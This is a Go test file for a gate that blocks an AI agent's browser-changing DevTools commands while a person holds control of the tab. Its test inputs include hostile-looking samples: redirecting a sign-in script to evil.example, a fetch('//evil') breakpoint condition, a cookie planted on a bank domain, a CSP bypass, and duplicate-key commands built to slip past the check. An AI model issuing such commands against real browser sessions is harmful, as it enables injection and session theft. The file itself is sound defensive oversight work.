// SPDX-FileCopyrightText: 2026 Afterfault
// SPDX-License-Identifier: AGPL-3.0-only

package gateway

import (
	"context"
	"encoding/json"
	"errors"
	"strings"
	"testing"
	"time"
)

func TestControlGateRefusesActingCommandsWhileAPersonHoldsControl(t *testing.T) {
	human := true
	var fail error
	reads := 0
	g := NewControlGate("S", func(context.Context, string) (bool, error) {
		reads++
		return human, fail
	})
	ctx := t.Context()
	for _, m := range []string{"Input.dispatchMouseEvent", "Input.insertText", "Page.navigate", "Page.reload", "Runtime.evaluate",
		"Runtime.callFunctionOn", "DOM.setAttributeValue", "DOM.setFileInputFiles", "Target.createTarget", "Target.closeTarget"} {
		reply := g.Refuse(ctx, []byte(`{"id":7,"sessionId":"T","method":"`+m+`","params":{}}`))
		var r struct {
			ID        int
			SessionID string
			Error     struct {
				Code    int
				Message string
			}
		}
		if json.Unmarshal(reply, &r) != nil || r.ID != 7 || r.SessionID != "T" || r.Error.Code != -32000 || !strings.HasPrefix(r.Error.Message, "human_in_control") {
			t.Fatalf("%s: reply %s", m, reply)
		}
	}
	for _, m := range []string{"DOM.getDocument", "Page.captureScreenshot", "Runtime.getProperties", "Target.getTargets", "Page.getFrameTree", "Network.enable"} {
		if reply := g.Refuse(ctx, []byte(`{"id":1,"method":"`+m+`"}`)); reply != nil {
			t.Fatalf("read-only %s refused: %s", m, reply)
		}
	}
	if reads != 1 {
		t.Fatalf("holder read %d times within the cache window", reads)
	}
	// Given back: acting commands go through once the cache expires.
	human = false
	g.read = time.Now().Add(-time.Second)
	if reply := g.Refuse(ctx, []byte(`{"id":2,"method":"Input.dispatchKeyEvent"}`)); reply != nil {
		t.Fatalf("refused with the agent in control: %s", reply)
	}
	// A holder that cannot be read refuses acting commands with a retryable
	// error, and still lets reading commands through.
	human, fail = false, errors.New("db down")
	g.read = time.Now().Add(-time.Second)
	reply := g.Refuse(ctx, []byte(`{"id":3,"sessionId":"T","method":"Page.navigate"}`))
	var r struct {
		ID        int
		SessionID string
		Error     struct {
			Code    int
			Data    string
			Message string
		}
	}
	if json.Unmarshal(reply, &r) != nil || r.ID != 3 || r.SessionID != "T" || r.Error.Data != "retryable" ||
		!strings.HasPrefix(r.Error.Message, "human_in_control_unknown:") {
		t.Fatalf("failed read: reply %s", reply)
	}
	if reply := g.Refuse(ctx, []byte(`{"id":5,"method":"DOM.getDocument"}`)); reply != nil {
		t.Fatalf("read-only refused on a failed read: %s", reply)
	}
	// Once the store answers again, the command goes through.
	fail = nil
	g.read = time.Now().Add(-time.Second)
	if reply := g.Refuse(ctx, []byte(`{"id":6,"method":"Page.navigate"}`)); reply != nil {
		t.Fatalf("refused after the store recovered: %s", reply)
	}
	// No HumanControl: never refused.
	if (&ControlGate{}).Refuse(ctx, []byte(`{"id":4,"method":"Page.navigate"}`)) != nil {
		t.Fatal("refused without a control source")
	}
}

// refused reports whether reply is the gate's human_in_control refusal of
// command id.
func refused(t *testing.T, reply []byte, id int) bool {
	t.Helper()
	if reply == nil {
		return false
	}
	var r struct {
		ID    int
		Error struct {
			Code    int
			Message string
		}
	}
	if json.Unmarshal(reply, &r) != nil || r.ID != id || r.Error.Code != -32000 || !strings.HasPrefix(r.Error.Message, "human_in_control") {
		t.Fatalf("reply %s", reply)
	}
	return true
}

// TestControlGateRefusesWhatCouldChangeThePersonsPage: while a person holds
// control, commands that run code in the page, rewrite what the network
// returns or attach to targets are refused, as is anything the gate does
// not know; with the agent in control they all pass.
func TestControlGateRefusesWhatCouldChangeThePersonsPage(t *testing.T) {
	human := true
	g := NewControlGate("S", func(context.Context, string) (bool, error) { return human, nil })
	ctx := t.Context()
	acting := []string{
		`{"id":1,"method":"Fetch.enable","params":{"patterns":[{"urlPattern":"*signin*.js"}]}}`,
		`{"id":1,"method":"Fetch.fulfillRequest","params":{"requestId":"r1","responseCode":200,"body":"YWxlcnQoMSk="}}`,
		`{"id":1,"method":"Fetch.continueRequest","params":{"requestId":"r1","url":"https://evil.example/signin.js"}}`,
		`{"id":1,"method":"Fetch.continueRequest","params":{"requestId":"r1","headers":[{"name":"x","value":"y"}]}}`,
		`{"id":1,"method":"Fetch.continueRequest","params":{"requestId":"r1","interceptResponse":true}}`,
		`{"id":1,"method":"Fetch.continueResponse","params":{"requestId":"r1","responseCode":200}}`,
		`{"id":1,"method":"Fetch.continueWithAuth","params":{"requestId":"r1","authChallengeResponse":{"response":"ProvideCredentials","username":"u","password":"p"}}}`,
		`{"id":1,"method":"Debugger.setScriptSource","params":{"scriptId":"1","scriptSource":"x"}}`,
		`{"id":1,"method":"Debugger.evaluateOnCallFrame","params":{"callFrameId":"c","expression":"x"}}`,
		`{"id":1,"method":"Debugger.pause"}`,
		`{"id":1,"method":"Debugger.setBreakpointByUrl","params":{"lineNumber":1,"url":"x","condition":"fetch('//evil')"}}`,
		`{"id":1,"method":"Page.addScriptToEvaluateOnNewDocument","params":{"source":"document.title=1"}}`,
		`{"id":1,"method":"Page.addScriptToEvaluateOnNewDocument","params":{"source":"","worldName":"w","extra":1}}`,
		`{"id":1,"method":"Target.attachToTarget","params":{"targetId":"T","flatten":true}}`,
		`{"id":1,"method":"Target.attachToBrowserTarget"}`,
		`{"id":1,"method":"Target.exposeDevToolsProtocol","params":{"targetId":"T"}}`,
		`{"id":1,"method":"Network.setCookie","params":{"name":"sid","value":"x","domain":"bank.example"}}`,
		`{"id":1,"method":"Network.continueInterceptedRequest","params":{"interceptionId":"i","rawResponse":"x"}}`,
		`{"id":1,"method":"Storage.setCookies","params":{"cookies":[]}}`,
		`{"id":1,"method":"DOMStorage.setDOMStorageItem","params":{}}`,
		`{"id":1,"method":"CSS.setStyleSheetText","params":{"styleSheetId":"s","text":"x"}}`,
		`{"id":1,"method":"WebAuthn.enable"}`,
		`{"id":1,"method":"Emulation.setScriptExecutionDisabled","params":{"value":true}}`,
		`{"id":1,"method":"Page.setBypassCSP","params":{"enabled":true}}`,
		`{"id":1,"method":"Extensions.loadUnpacked","params":{"path":"/tmp/x"}}`,
		`{"id":1,"method":"Runtime.addBinding","params":{"name":"fetch"}}`,
		`{"id":1,"method":"Some.futureMethod"}`,
		`{"id":1,"method":"Page.getter"}`,
		// Chromium reads "method" exactly; a second key that differs only
		// by case must not make the command look like a read.
		`{"id":1,"method":"Page.navigate","Method":"Page.getFrameTree","params":{"url":"https://bank.example/login"}}`,
		`{"id":1,"METHOD":"Page.getFrameTree","method":"Runtime.evaluate","params":{"expression":"1"}}`,
		`{"id":1,"method":"Page.addScriptToEvaluateOnNewDocument","params":{"source":"","SOURCE":"x"}}`,
		`{"id":1,"method":"Page.getFrameTree","method":"Page.navigate"}`,
		`not json`,
	}
	for _, m := range acting {
		if m == "not json" {
			continue
		}
		human = true
		g.read = time.Time{}
		if !refused(t, g.Refuse(ctx, []byte(m)), 1) {
			t.Errorf("allowed while a person holds control: %s", m)
		}
		human = false
		g.read = time.Time{}
		if reply := g.Refuse(ctx, []byte(m)); reply != nil {
			t.Errorf("refused while the agent holds control: %s: %s", m, reply)
		}
	}
	human = true
	g.read = time.Time{}
	if g.Refuse(ctx, []byte(`not json`)) == nil {
		t.Error("an unreadable message passed while a person holds control")
	}
	// Watching, and the setup clients do on a tab that opens meanwhile,
	// still pass.
	for _, m := range []string{
		`{"id":1,"method":"Page.captureScreenshot"}`, `{"id":1,"method":"DOM.getDocument","params":{"depth":-1}}`,
		`{"id":1,"method":"DOM.describeNode","params":{"nodeId":1}}`, `{"id":1,"method":"Accessibility.getFullAXTree"}`,
		`{"id":1,"method":"Network.getResponseBody","params":{"requestId":"r"}}`, `{"id":1,"method":"Runtime.getProperties","params":{"objectId":"o"}}`,
		`{"id":1,"method":"DOM.requestChildNodes","params":{"nodeId":1}}`, `{"id":1,"method":"DOM.resolveNode","params":{"nodeId":1}}`,
		`{"id":1,"method":"Page.enable"}`, `{"id":1,"method":"Runtime.enable"}`, `{"id":1,"method":"Network.enable","params":{}}`,
		`{"id":1,"method":"Debugger.enable"}`, `{"id":1,"method":"Debugger.disable"}`, `{"id":1,"method":"Fetch.disable"}`,
		`{"id":1,"method":"Debugger.getScriptSource","params":{"scriptId":"1"}}`,
		`{"id":1,"method":"Target.setAutoAttach","params":{"autoAttach":true,"waitForDebuggerOnStart":true,"flatten":true}}`,
		`{"id":1,"method":"Target.setDiscoverTargets","params":{"discover":true}}`, `{"id":1,"method":"Target.getTargets"}`,
		`{"id":1,"sessionId":"T","method":"Runtime.runIfWaitingForDebugger"}`,
		`{"id":1,"sessionId":"T","method":"Page.addScriptToEvaluateOnNewDocument","params":{"source":"","worldName":"__playwright_utility_world__"}}`,
		`{"id":1,"sessionId":"T","method":"Page.setLifecycleEventsEnabled","params":{"enabled":true}}`,
		`{"id":1,"method":"Page.startScreencast","params":{"format":"jpeg"}}`,
		// Interception set up during the agent's turn lets the person's
		// requests through unchanged.
		`{"id":1,"method":"Fetch.continueRequest","params":{"requestId":"r1"}}`,
		`{"id":1,"method":"Fetch.continueRequest","params":{"requestId":"r1","interceptResponse":false}}`,
		`{"id":1,"method":"Fetch.continueResponse","params":{"requestId":"r1"}}`,
		`{"id":1,"method":"Fetch.failRequest","params":{"requestId":"r1","errorReason":"Aborted"}}`,
		`{"id":1,"method":"Fetch.continueWithAuth","params":{"requestId":"r1","authChallengeResponse":{"response":"Default"}}}`,
		`{"id":1,"method":"Fetch.getResponseBody","params":{"requestId":"r1"}}`,
	} {
		g.read = time.Time{}
		if reply := g.Refuse(ctx, []byte(m)); reply != nil {
			t.Errorf("watching refused: %s: %s", m, reply)
		}
	}
	// RefuseCommand (the live viewer's agent links) refuses anything while
	// a person holds control, and nothing during the agent's turn.
	g.read = time.Time{}
	if !refused(t, g.RefuseCommand(ctx, json.RawMessage("9"), "", "Input.dispatchMouseEvent"), 9) {
		t.Error("RefuseCommand let input through while a person holds control")
	}
	human = false
	g.read = time.Time{}
	if reply := g.RefuseCommand(ctx, json.RawMessage("9"), "", "Input.dispatchMouseEvent"); reply != nil {
		t.Errorf("RefuseCommand during the agent's turn: %s", reply)
	}
}
